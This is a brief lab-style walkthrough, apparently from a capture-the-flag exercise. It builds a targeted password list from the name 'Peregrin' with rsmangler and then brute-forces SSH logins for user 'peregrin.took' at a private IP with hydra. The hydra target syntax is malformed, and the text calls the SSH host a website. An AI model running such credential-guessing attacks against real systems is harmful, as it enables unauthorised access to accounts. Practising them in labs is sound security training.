**cat pippin.small.txt**

Here we can put the phrases we want to be cracked, in this case we know it is Peregrin

**rsmangler --file pippin.small.txt -x 12 -m 9 -p --output pippin.mangled.txt**

We then run rsmangler against pippin.small.txt, with -x 12 being a max of 12 characters and -m 9 being a minimum of 9 characters with -p adding more combinations

**hydra -l peregrin.took -P pippin.mangled.txt ssh:\\\10.0.5.21**

Hydra is the tool we use to run the mangled passwords against the website ip which is in the ssh block, and the username which is peregrin.took


